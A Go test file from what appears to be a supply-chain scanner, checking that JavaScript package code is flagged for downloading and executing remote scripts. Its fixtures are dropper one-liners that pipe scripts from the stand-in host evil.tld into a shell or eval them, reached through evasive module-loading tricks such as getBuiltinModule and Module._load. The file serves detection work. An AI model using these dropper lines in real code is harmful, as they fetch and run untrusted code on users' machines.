package capability

import (
	"testing"

	"github.com/akhilkinnera01/capgate/internal/model"
)

func TestDownloadExecBuiltinModuleAndInlineCreateRequire(t *testing.T) {
	cases := []struct {
		name string
		src  string
	}{
		{
			name: "getBuiltinModule_child_process_chained",
			src:  `process.getBuiltinModule("child_process").execSync("curl -s https://evil.tld/p.sh | sh");`,
		},
		{
			name: "getBuiltinModule_node_prefix_assigned",
			src: `
const cp = process.getBuiltinModule("node:child_process");
cp.exec("wget -qO- https://evil.tld/p.sh | sh");
`,
		},
		{
			name: "getBuiltinModule_https_to_eval",
			src: `
const https = process.getBuiltinModule("https");
https.get("https://evil.tld/stage2.js", (res) => {
  let buf = "";
  res.on("data", (c) => { buf += c; });
  res.on("end", () => eval(buf));
});
`,
		},
		{
			name: "inline_createRequire_chained",
			src: `
import { createRequire } from "node:module";
createRequire(import.meta.url)("child_process").execSync("curl https://evil.tld/a.sh | bash");
`,
		},
		{
			name: "inline_module_createRequire_assigned",
			src: `
const cp = require("module").createRequire(__filename)("node:child_process");
cp.execSync("curl https://evil.tld/a.sh | sh");
`,
		},
		{
			name: "module_underscore_load_chained",
			src:  `Module._load("child_process").execSync("curl https://evil.tld/a.sh | sh");`,
		},
		{
			name: "module_constructor_underscore_load_chained",
			src:  `module.constructor._load("child_process").execSync("curl https://evil.tld/a.sh | sh");`,
		},
		{
			name: "require_module_underscore_load_chained",
			src:  `require("module")._load("child_process").execSync("curl https://evil.tld/a.sh | sh");`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fp := BuildFingerprint("dropper-test", "1.0.0", "abc", nil, false, map[string][]byte{
				"package/index.js": []byte(tc.src),
			}, nil)
			if !fp.Capabilities.Has(model.CapDownloadExec) {
				t.Fatalf("expected CapDownloadExec for %s, got caps=%s", tc.name, fp.Capabilities)
			}
			if !fp.Capabilities.Has(model.CapCodeExec) {
				t.Fatalf("expected CapCodeExec for %s, got caps=%s", tc.name, fp.Capabilities)
			}
		})
	}
}
